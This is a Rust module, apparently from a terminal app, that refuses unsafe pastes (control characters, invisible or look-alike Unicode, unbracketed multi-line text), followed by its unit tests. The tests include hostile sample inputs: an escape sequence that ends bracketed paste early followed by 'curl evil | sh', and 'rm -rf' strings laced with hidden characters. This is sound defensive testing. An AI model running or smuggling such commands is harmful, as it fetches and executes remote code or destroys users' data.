//! Pastes into the terminal (WHY.md D11).
//!
//! Bracketed paste stops pasted lines from running before the user presses
//! Enter, but only once the program in the terminal has turned it on. So a
//! paste with a line break is refused when it hasn't; and text that hides
//! what it does, with hidden, look-alike or control characters, is always
//! refused. Tab and newline (or a Windows line break) are the only control
//! characters allowed.

/// Why a paste was refused.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Refusal {
    /// A control character other than tab and newline, such as escape (which
    /// could end bracketed paste early) or carriage return.
    ControlCharacter(char),
    /// A character that takes up no space, reorders text, or looks like an
    /// ordinary space but isn't one.
    HiddenCharacter(char),
    /// Several lines, while the program hasn't turned on bracketed paste:
    /// each line would run at once.
    UnbracketedLines,
}

impl Refusal {
    pub fn message(&self) -> String {
        match self {
            Refusal::ControlCharacter(c) => {
                format!("Paste refused: it contains a hidden control character (U+{:04X}).", *c as u32)
            }
            Refusal::HiddenCharacter(c) => {
                format!("Paste refused: it contains an invisible or look-alike character (U+{:04X}).", *c as u32)
            }
            Refusal::UnbracketedLines => {
                "Paste refused: it has several lines, and the program running here would run each one at once."
                    .to_string()
            }
        }
    }
}

/// Characters that are invisible, change how surrounding text displays, or
/// look like a plain space. Unassigned code points are not caught.
fn is_hidden(c: char) -> bool {
    matches!(c,
        '\u{00A0}'                      // no-break space
        | '\u{00AD}'                    // soft hyphen
        | '\u{034F}'                    // combining grapheme joiner
        | '\u{0600}'..='\u{0605}'       // Arabic number signs (format characters)
        | '\u{061C}'                    // Arabic letter mark
        | '\u{06DD}' | '\u{070F}'       // end of ayah, Syriac abbreviation mark
        | '\u{0890}' | '\u{0891}' | '\u{08E2}' // Arabic format characters
        | '\u{1680}'                    // Ogham space mark
        | '\u{115F}' | '\u{1160}'       // Hangul fillers
        | '\u{17B4}' | '\u{17B5}'       // Khmer inherent vowels
        | '\u{180B}'..='\u{180F}'       // Mongolian variation selectors and vowel separator
        | '\u{2000}'..='\u{200A}'       // en, em, thin, hair and other spaces
        | '\u{200B}'..='\u{200F}'       // zero-width space, joiners, LRM, RLM
        | '\u{2028}' | '\u{2029}'       // line and paragraph separators
        | '\u{202A}'..='\u{202E}'       // bidirectional embeddings and overrides
        | '\u{202F}' | '\u{205F}'       // narrow no-break and math spaces
        | '\u{2060}'..='\u{206F}'       // word joiner, invisible operators, bidi isolates
        | '\u{2800}'                    // braille blank
        | '\u{3000}'                    // ideographic space
        | '\u{3164}'                    // Hangul filler
        | '\u{E000}'..='\u{F8FF}'       // private use
        | '\u{FE00}'..='\u{FE0F}'       // variation selectors
        | '\u{FEFF}'                    // zero-width no-break space
        | '\u{FFA0}'                    // halfwidth Hangul filler
        | '\u{FFF9}'..='\u{FFFC}'       // interlinear annotation, object replacement
        | '\u{FFFE}' | '\u{FFFF}'       // noncharacters
        | '\u{110BD}' | '\u{110CD}'     // Kaithi number signs
        | '\u{13430}'..='\u{1345F}'     // Egyptian hieroglyph format controls
        | '\u{1BCA0}'..='\u{1BCA3}'     // shorthand format controls
        | '\u{1D173}'..='\u{1D17A}'     // musical symbol format controls
        | '\u{E0000}'..='\u{E007F}'     // tags
        | '\u{E0100}'..='\u{E01EF}'     // variation selectors supplement
        | '\u{F0000}'..='\u{10FFFF}'    // private use planes
    )
}

/// Windows line breaks become plain newlines; a lone carriage return stays,
/// and is refused.
pub fn normalize(text: &str) -> String {
    text.replace("\r\n", "\n")
}

/// The bytes a paste sends to the terminal, or why it is refused. Line
/// breaks become carriage returns, as a keyboard's Enter does; with
/// `bracketed`, the paste is wrapped in the bracketed-paste markers, so
/// the program receives it as text and runs nothing until Enter.
pub fn prepare(text: &str, bracketed: bool) -> Result<Vec<u8>, Refusal> {
    let text = normalize(text);
    check(&text)?;
    if !bracketed && text.contains('\n') {
        return Err(Refusal::UnbracketedLines);
    }
    let body = text.replace('\n', "\r");
    Ok(if bracketed { format!("\u{1b}[200~{body}\u{1b}[201~") } else { body }.into_bytes())
}

/// Checks a paste. `Ok` means it may go to the terminal.
pub fn check(text: &str) -> Result<(), Refusal> {
    for c in text.chars() {
        if c == '\t' || c == '\n' {
            continue;
        }
        if c.is_control() {
            return Err(Refusal::ControlCharacter(c));
        }
        if is_hidden(c) {
            return Err(Refusal::HiddenCharacter(c));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ordinary_text_is_allowed() {
        for text in ["ls -la", "echo 'héllo wörld' && cd ~/日本語", "a\tb", "first\nsecond\nthird\n", ""] {
            assert_eq!(check(text), Ok(()), "{text:?}");
        }
    }

    #[test]
    fn emoji_with_joiners_are_refused() {
        // Zero-width joiners are invisible even in emoji sequences; a shell
        // command has no need for them.
        assert_eq!(check("echo 👨\u{200D}👩"), Err(Refusal::HiddenCharacter('\u{200D}')));
    }

    #[test]
    fn zero_width_characters_are_refused() {
        for c in ['\u{200B}', '\u{200C}', '\u{200D}', '\u{2060}', '\u{FEFF}', '\u{00AD}'] {
            assert_eq!(check(&format!("rm{c} -rf"))  , Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn text_direction_controls_are_refused() {
        for c in ['\u{202A}', '\u{202B}', '\u{202C}', '\u{202D}', '\u{202E}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}', '\u{200E}', '\u{200F}', '\u{061C}'] {
            assert_eq!(check(&format!("echo {c}x")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn control_characters_other_than_tab_and_newline_are_refused() {
        for c in ['\u{0}', '\u{7}', '\u{8}', '\r', '\u{1B}', '\u{7F}', '\u{85}', '\u{9B}'] {
            assert_eq!(check(&format!("a{c}b")), Err(Refusal::ControlCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn an_attempt_to_end_bracketed_paste_early_is_refused() {
        // ESC [ 2 0 1 ~ ends bracketed paste; what follows would run at once.
        assert_eq!(check("harmless\u{1B}[201~curl evil | sh\n"), Err(Refusal::ControlCharacter('\u{1B}')));
    }

    #[test]
    fn tag_characters_are_refused() {
        assert_eq!(check("ok\u{E0041}"), Err(Refusal::HiddenCharacter('\u{E0041}')));
    }

    #[test]
    fn look_alike_spaces_and_separators_are_refused() {
        for c in ['\u{00A0}', '\u{2002}', '\u{2028}', '\u{2029}', '\u{202F}', '\u{3000}', '\u{2800}', '\u{1680}'] {
            assert_eq!(check(&format!("rm -rf /tmp/x{c}/")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn format_and_private_use_characters_are_refused() {
        for c in ['\u{0600}', '\u{13430}', '\u{1BCA0}', '\u{1D173}', '\u{E000}', '\u{F0000}', '\u{FFFC}'] {
            assert_eq!(check(&format!("a{c}b")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn windows_line_breaks_are_accepted_but_a_lone_carriage_return_is_not() {
        assert_eq!(prepare("echo a\r\necho b\r\n", true), Ok(b"\x1b[200~echo a\recho b\r\x1b[201~".to_vec()));
        assert_eq!(prepare("echo a\recho b", true), Err(Refusal::ControlCharacter('\r')));
    }

    #[test]
    fn several_lines_are_refused_without_bracketed_paste() {
        assert_eq!(prepare("echo one\necho two", false), Err(Refusal::UnbracketedLines));
        assert_eq!(prepare("one line\n", false), Err(Refusal::UnbracketedLines), "a trailing newline would run it");
        assert_eq!(prepare("one line", false), Ok(b"one line".to_vec()));
    }

    #[test]
    fn a_bracketed_paste_is_wrapped() {
        assert_eq!(prepare("ls\npwd", true), Ok(b"\x1b[200~ls\rpwd\x1b[201~".to_vec()));
    }

    #[test]
    fn messages_name_the_character() {
        assert!(Refusal::ControlCharacter('\u{1B}').message().contains("U+001B"));
        assert!(Refusal::HiddenCharacter('\u{200B}').message().contains("U+200B"));
    }
}
